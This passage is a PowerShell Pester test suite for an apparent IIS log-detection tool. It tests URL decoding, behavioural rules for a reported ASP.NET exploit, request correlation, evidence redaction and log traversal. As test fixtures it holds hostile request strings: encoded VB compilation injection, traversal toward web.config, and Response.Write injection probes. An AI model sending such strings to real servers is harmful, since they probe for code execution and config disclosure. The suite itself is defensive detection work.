        $f.HasEncodedSlash | Should -BeTrue
    }
    It 'bounds decode depth' {
        (Get-UrlFeatures '/a%25252fb' '').DecodeDepth | Should -BeLessOrEqual 3
    }
    It 'flags <Token>' -ForEach @(
        @{ Token = 'encoded backslash'; Stem = '/a%5Cb'; Prop = 'HasEncodedBackslash' }
        @{ Token = 'encoded hash';      Stem = '/a%23b'; Prop = 'HasEncodedHash' }
    ) {
        (Get-UrlFeatures $Stem '').$Prop | Should -BeTrue
    }
    It 'decodes Unicode quotes and separators to their characters' {
        (Get-UrlFeatures '/a%E2%80%9Cb' '').HasUnicodeQuote   | Should -BeTrue
        (Get-UrlFeatures '/a%EF%BC%82b' '').HasUnicodeQuote   | Should -BeTrue
        (Get-UrlFeatures '/a%E2%80%A8b' '').HasUnicodeLineSep | Should -BeTrue
    }
    It 'detects traversal and repeated traversal' {
        (Get-UrlFeatures '/a/../b' '').HasTraversal               | Should -BeTrue
        (Get-UrlFeatures '/a/..%2f..%2fb' '').HasRepeatedTraversal | Should -BeTrue
    }
    It 'detects an ASP.NET cookieless element' {
        (Get-UrlFeatures '/app/(S(abcdef))/default.aspx' '').HasCookieless | Should -BeTrue
    }
    It 'does not flag a normal request' {
        $f = Get-UrlFeatures '/store/products/item.aspx' 'id=42&page=2'
        $f.DoubleEncoded       | Should -BeFalse
        $f.HasEncodedBackslash | Should -BeFalse
        $f.HasUnicodeQuote     | Should -BeFalse
        $f.HasUnicodeLineSep   | Should -BeFalse
        $f.HasTraversal        | Should -BeFalse
        $f.HasCookieless       | Should -BeFalse
        $f.HasRepeatedSep      | Should -BeFalse
    }
    It 'bounds very long input' {
        $f = Get-UrlFeatures ('/' + ('a' * 20000)) ('q=' + ('b' * 20000))
        $f.StemRaw.Length  | Should -BeLessOrEqual 8192
        $f.QueryRaw.Length | Should -BeLessOrEqual 8192
    }
    It 'does not throw on malformed encoding' {
        { Get-UrlFeatures '/a%ZZ%%2' 'x=%' } | Should -Not -Throw
    }
}

Describe 'Behavioural rules (B3 / NEM-HTTP-*)' {
    BeforeAll {
        $script:EvidenceTypes = 'Exposure', 'ExploitationAttempt', 'PotentialExecutionArtifact', 'PostExploitationActivity', 'Persistence', 'PotentialDataExfiltration', 'ConfirmedCompromiseEvidence', 'CoverageGap', 'Context'
        function Rec([string]$Stem, [string]$Query, [string]$Ua = '', [string]$Status = '200') {
            [pscustomobject]@{ UriStem = $Stem; UriQuery = $Query; UserAgent = $Ua; HttpStatus = $Status }
        }
        function FiredIds($rec) { @((Invoke-NemRules $rec).RuleId) }
    }

    It 'has seven rules, each with valid metadata' {
        @($NemRules).Count | Should -Be 7
        foreach ($r in $NemRules) {
            $r.Id           | Should -Match '^NEM-HTTP-\d{3}$'
            $r.Severity     | Should -BeIn @('High', 'Medium', 'Info')
            $r.EvidenceType | Should -BeIn $EvidenceTypes
            $r.Confidence   | Should -BeIn @('Low', 'Moderate', 'High')
        }
    }

    # --- positive ---
    It 'NEM-HTTP-001 flags encoded VB compilation injection' {
        FiredIds (Rec '/WinSxS/x/default.aspx' '%23If%20P=0') | Should -Contain 'NEM-HTTP-001'
    }
    It 'NEM-HTTP-001 flags the double-encoded variant' {
        FiredIds (Rec '/WinSxS/x/default.aspx' '%2523If%20P=0') | Should -Contain 'NEM-HTTP-001'
    }
    It 'NEM-HTTP-004 flags a cookieless traversal request' {
        FiredIds (Rec '/app/(S(abcdef))/x' 'p=..%2f..%2f..%2fweb.config') | Should -Contain 'NEM-HTTP-004'
    }
    It 'NEM-HTTP-005 flags suspicious ASP.NET target variations' {
        FiredIds (Rec '/winsxs/amd64/default.aspx' 'a=..%2f..%2f..%2f..%2f&c=Public+Class+X') | Should -Contain 'NEM-HTTP-005'
    }
    It 'NEM-HTTP-002 flags combined response manipulation' {
        FiredIds (Rec '/x.aspx' 'p=Response.Write(1);Response.End()') | Should -Contain 'NEM-HTTP-002'
    }
    It 'NEM-HTTP-006 flags a dynamic response-marker header' {
        FiredIds (Rec '/x.aspx' 'p=Response.AddHeader(%22X-NemesIIS%22,%22v%22)') | Should -Contain 'NEM-HTTP-006'
    }
    It 'NEM-HTTP-003 flags a calculated-output execution check' {
        FiredIds (Rec '/x.aspx' 'p=Response.Write(12345678-1)') | Should -Contain 'NEM-HTTP-003'
    }
    It 'NEM-HTTP-007 flags a community-reported scanner User-Agent' {
        FiredIds (Rec '/' '' 'nemesiis-cve-2026-142748-weaponized') | Should -Contain 'NEM-HTTP-007'
    }

    # --- negative ---
    It 'does not flag <Case>' -ForEach @(
        @{ Case = 'a Firefox UA';                     Stem = '/';                      Query = '';                                    Ua = 'Mozilla/5.0+(Windows+NT+10.0;+rv:137.0)+Gecko/20100101+Firefox/137.0' }
        @{ Case = 'a Chrome UA';                      Stem = '/';                      Query = '';                                    Ua = 'Mozilla/5.0+(Windows+NT+10.0)+AppleWebKit/537.36+Chrome/131.0' }
        @{ Case = 'an ordinary aspx request';         Stem = '/store/item.aspx';       Query = 'id=42&page=2';                        Ua = '' }
        @{ Case = 'a single Response.Write mention';  Stem = '/blog/post.aspx';        Query = 'note=I+called+Response.Write+once';    Ua = '' }
        @{ Case = 'a legitimate numeric expression';  Stem = '/calc.aspx';             Query = 'total=1000-50';                       Ua = '' }
        @{ Case = 'a long but benign URL';            Stem = ('/' + ('seg/' * 400));   Query = '';                                    Ua = '' }
        @{ Case = 'an App_Code path alone';           Stem = '/App_Code/helper.ashx';  Query = '';                                    Ua = '' }
    ) {
        FiredIds (Rec $Stem $Query $Ua) | Should -BeNullOrEmpty
    }
    It 'HTTP status alone drives nothing (200 and 403)' {
        FiredIds (Rec '/store/item.aspx' 'id=1' '' '200') | Should -BeNullOrEmpty
        FiredIds (Rec '/store/item.aspx' 'id=1' '' '403') | Should -BeNullOrEmpty
    }

    It 'bounded regex fails closed on catastrophic input instead of hanging' {
        Test-RxTimed (('a' * 35) + '!') '^(a+)+$' | Should -BeFalse
    }
}

Describe 'Event correlation (Phase C / NEM-CORR-001)' {
    BeforeAll {
        $script:CorrOut = New-Object System.Collections.Generic.List[object]
        function Add-Finding { param([string]$Check, [string]$Severity, [string]$Detail, [string]$EvidenceType, [string]$Confidence, [string]$RuleId, [hashtable]$Extra)
            $script:CorrOut.Add([pscustomobject]@{ Check = $Check; Severity = $Severity; Detail = $Detail; EvidenceType = $EvidenceType; Confidence = $Confidence; RuleId = $RuleId; Extra = $Extra }) }
        function Susp($Ip, $Min, [string[]]$Patterns, [string[]]$Rules, $Sev = 'Medium', $Status = '200', $Line = 1, $Site = '') {
            [pscustomobject]@{ TimestampUtc = [datetime]::new(2026, 12, 9, 10, $Min, 0, [DateTimeKind]::Utc); ClientIp = $Ip; SiteId = $Site; UriStem = '/x'; HttpStatus = $Status; SourceFile = 'C:\logs\u_ex.log'; LineNumber = $Line; Patterns = $Patterns; RuleIds = $Rules; Severity = $Sev }
        }
        function CorrFindings { @($CorrOut | Where-Object { $_.RuleId -eq 'NEM-CORR-001' }) }
    }
    BeforeEach { $script:CorrOut.Clear() }

    It 'correlates several requests from one IP in the window into one sequence' {
        $recs = @(
            (Susp '203.0.113.9' 0  @('NEM-HTTP-001') @('NEM-HTTP-001') 'Medium' '200' 1),
            (Susp '203.0.113.9' 5  @('NEM-HTTP-005') @('NEM-HTTP-005') 'Medium' '500' 2),
            (Susp '203.0.113.9' 10 @('attacker-request') @() 'Medium' '200' 3)
        )
        Invoke-RequestCorrelation -Records $recs -WindowMinutes 15
        $f = @(CorrFindings)
        $f.Count       | Should -Be 1
        $f[0].Detail   | Should -Match '3 suspicious request'
        $f[0].Detail   | Should -Match 'NEM-HTTP-001'
        $f[0].Detail   | Should -Match 'NEM-HTTP-005'
        $f[0].Detail   | Should -Match '200=2'
        $f[0].Detail   | Should -Match 'not proof of causation'
        $f[0].Confidence | Should -Be 'High'
    }
    It 'does not merge unrelated events close in time but from different IPs' {
        $recs = @(
            (Susp '203.0.113.9'  0 @('NEM-HTTP-001') @('NEM-HTTP-001') 'Medium' '200' 1),
            (Susp '198.51.100.7' 1 @('NEM-HTTP-002') @('NEM-HTTP-002') 'Medium' '200' 2)
        )
        Invoke-RequestCorrelation -Records $recs -WindowMinutes 15
        (CorrFindings).Count | Should -Be 0
    }
    It 'splits requests from one IP that fall outside the window' {
        $recs = @(
            (Susp '203.0.113.9' 0  @('NEM-HTTP-001') @('NEM-HTTP-001') 'Medium' '200' 1),
            (Susp '203.0.113.9' 40 @('NEM-HTTP-002') @('NEM-HTTP-002') 'Medium' '200' 2)
        )
        Invoke-RequestCorrelation -Records $recs -WindowMinutes 15
        (CorrFindings).Count | Should -Be 0
    }
    It 'does not report a single isolated request' {
        Invoke-RequestCorrelation -Records @((Susp '203.0.113.9' 0 @('NEM-HTTP-001') @('NEM-HTTP-001'))) -WindowMinutes 15
        (CorrFindings).Count | Should -Be 0
    }
    It 'escalates to High when the cluster contains a High request' {
        $recs = @(
            (Susp '203.0.113.9' 0 @('NEM-HTTP-003') @('NEM-HTTP-003') 'High'   '200' 1),
            (Susp '203.0.113.9' 2 @('attacker-request') @()           'Medium' '200' 2)
        )
        Invoke-RequestCorrelation -Records $recs -WindowMinutes 15
        (CorrFindings)[0].Severity | Should -Be 'High'
    }
    It 'notes overlapping host process telemetry without asserting causation' {
        $recs = @(
            (Susp '203.0.113.9' 0 @('NEM-HTTP-001') @('NEM-HTTP-001') 'Medium' '200' 1),
            (Susp '203.0.113.9' 3 @('NEM-HTTP-005') @('NEM-HTTP-005') 'Medium' '200' 2)
        )
        $sig = @([pscustomobject]@{ TimeUtc = [datetime]::new(2026, 12, 9, 10, 2, 0, [DateTimeKind]::Utc); Image = 'C:\Windows\System32\inetsrv\w3wp.exe'; Source = 'Sysmon' })
        Invoke-RequestCorrelation -Records $recs -WindowMinutes 15 -ProcessSignals $sig
        (CorrFindings)[0].Detail | Should -Match 'Host process activity in the same window'
        (CorrFindings)[0].Detail | Should -Match 'w3wp\.exe'
    }
    It 'handles an empty set without error' {
        { Invoke-RequestCorrelation -Records @() -WindowMinutes 15 } | Should -Not -Throw
        (CorrFindings).Count | Should -Be 0
    }
}


Describe 'Report redaction and structure (Phase D)' {
    It 'Get-ShortHash is a stable 8-hex fingerprint' {
        Get-ShortHash 'abc' | Should -Be 'ba7816bf'
        Get-ShortHash 'abc' | Should -Be (Get-ShortHash 'abc')
    }
    It 'redacts <Case>' -ForEach @(
        @{ Case = 'an explicit machineKey'; In = 'machineKey validationKey="0123456789ABCDEF0123"'; Gone = '0123456789ABCDEF0123' }
        @{ Case = 'a query password';       In = 'GET /logon.aspx?pwd=SuperSecret1&x=2';            Gone = 'SuperSecret1' }
        @{ Case = 'a viewstate blob';        In = 'POST /x __VIEWSTATE=abcdEFGH1234zzzz';            Gone = 'abcdEFGH1234zzzz' }
        @{ Case = 'an auth token';           In = 'Authorization: Bearer abcdef123456';             Gone = 'abcdef123456' }
    ) {
        $out = Protect-Evidence $In
        $out | Should -Not -Match ([regex]::Escape($Gone))
        $out | Should -Match 'REDACTED'
    }
    It 'leaves ordinary detail text alone' {
        Protect-Evidence '45.86.68.64: 3 request(s), 2 with HTTP 200, 900,000 bytes in responses' | Should -Match '900,000 bytes'
        Protect-Evidence 'GET /store/item.aspx?id=42&page=2' | Should -Be 'GET /store/item.aspx?id=42&page=2'
    }
    It 'maps evidence types to a recommended action' {
        Get-RecommendedAction 'Exposure'                  | Should -Match 'fix'
        Get-RecommendedAction 'PotentialDataExfiltration' | Should -Match 'rotate'
        Get-RecommendedAction 'Persistence'               | Should -Match 'persistence'
    }
    It 'Get-ReportRows redacts, structures and (for CSV) guards formulas' {
        $row = [pscustomobject]@{ Severity = 'Medium'; Check = 'x'; Detail = '=cmd pwd=TopSecretValue'; Host = 'h'; Tool = 't'; EvidenceType = 'ExploitationAttempt'; Confidence = 'Moderate'; RuleId = 'NEM-HTTP-001'; MatchedIndicators = 'vb-conditional-compile' }
        $csv = Get-ReportRows @($row) $true
        $csv.Detail | Should -Not -Match 'TopSecretValue'
        $csv.Detail | Should -Match "^'"
        (Get-ReportRows @($row) $false).Detail | Should -Not -Match "^'"
        $names = $csv.PSObject.Properties.Name
        foreach ($col in 'Severity', 'Check', 'Detail', 'Host', 'Tool', 'EvidenceType', 'Confidence', 'RuleId', 'TimestampUTC', 'SourceFile', 'SourceLineNumber', 'SourceIP', 'HttpMethod', 'HttpStatus', 'MatchedIndicators', 'CorrelationId', 'RecommendedAction') {
            $names | Should -Contain $col
        }
    }
}


Describe 'Offline log traversal (Phase D)' {
    It 'flags UNC and network paths as remote' {
        Test-RemotePath '\\server\share\logs' | Should -BeTrue
        Test-RemotePath '//server/share'          | Should -BeTrue
    }
    It 'treats an ordinary relative path as local' {
        Test-RemotePath 'logs\sub\u_ex.log' | Should -BeFalse
    }
    It 'enumerates with an extension filter and bounded depth' {
        $root = Join-Path $TestDrive 'logs'
        New-Item -ItemType Directory -Path $root -Force | Out-Null
        1..3 | ForEach-Object { Set-Content -LiteralPath (Join-Path $root "u_ex$_.log") -Value 'x' }
        Set-Content -LiteralPath (Join-Path $root 'readme.txt') -Value 'x'
        $deep = Join-Path (Join-Path (Join-Path $root 'a') 'b') 'c'
        New-Item -ItemType Directory -Path $deep -Force | Out-Null
        Set-Content -LiteralPath (Join-Path $deep 'deep.log') -Value 'x'

        $all = Get-BoundedFiles $root '.log'
        $all.Files.Count   | Should -Be 4
        $all.Files.Name    | Should -Not -Contain 'readme.txt'

        $shallow = Get-BoundedFiles $root '.log' 1
        $shallow.Files.Count     | Should -Be 3
        ($shallow.Notes -join ';') | Should -Match 'depth cap'
    }
    It 'bounds the number of files returned' {
        $root = Join-Path $TestDrive 'many'
        New-Item -ItemType Directory -Path $root -Force | Out-Null
        1..5 | ForEach-Object { Set-Content -LiteralPath (Join-Path $root "f$_.log") -Value 'x' }
        $r = Get-BoundedFiles $root '.log' 12 3
        $r.Files.Count     | Should -Be 3
        ($r.Notes -join ';') | Should -Match 'file cap'
    }
    It 'returns nothing for a missing root without throwing' {
        (Get-BoundedFiles (Join-Path $TestDrive 'nope') '.log').Files.Count | Should -Be 0
    }
}


Describe 'Telemetry coverage states (Phase D)' {
    It 'defines the six documented states' {
        $CoverageStates.Count | Should -Be 6
        $CoverageStates | Should -Contain 'No relevant events'
        $CoverageStates | Should -Contain 'Successfully inspected'
    }
    It 'maps "<Msg>" to <State>' -ForEach @(
        @{ Msg = 'No events were found matching the specified selection criteria.'; State = 'No relevant events' }
        @{ Msg = 'Attempted to perform an unauthorized operation.';                 State = 'Access denied' }
        @{ Msg = 'Access is denied';                                                State = 'Access denied' }
        @{ Msg = 'There is not an event log on the localhost computer that matches'; State = 'Not available' }
        @{ Msg = 'The RPC server is unavailable';                                   State = 'Read failed' }
        @{ Msg = '';                                                                State = 'Read failed' }
    ) {
        Get-CoverageStateFromError $Msg | Should -Be $State
    }
    It 'keeps gap states valid and distinct from the good states' {
        foreach ($g in $CoverageGapStates) { $CoverageStates | Should -Contain $g }
        $CoverageGapStates | Should -Not -Contain 'Successfully inspected'
        $CoverageGapStates | Should -Not -Contain 'No relevant events'
    }
}


Describe 'Output cap (Phase D)' {
    It 'drops lower-severity findings past the cap but always keeps High' {
        Test-FindingDropped 5   'Info'   10 | Should -BeFalse
        Test-FindingDropped 10  'Info'   10 | Should -BeTrue
        Test-FindingDropped 10  'Medium' 10 | Should -BeTrue
        Test-FindingDropped 999 'High'   10 | Should -BeFalse
    }
}
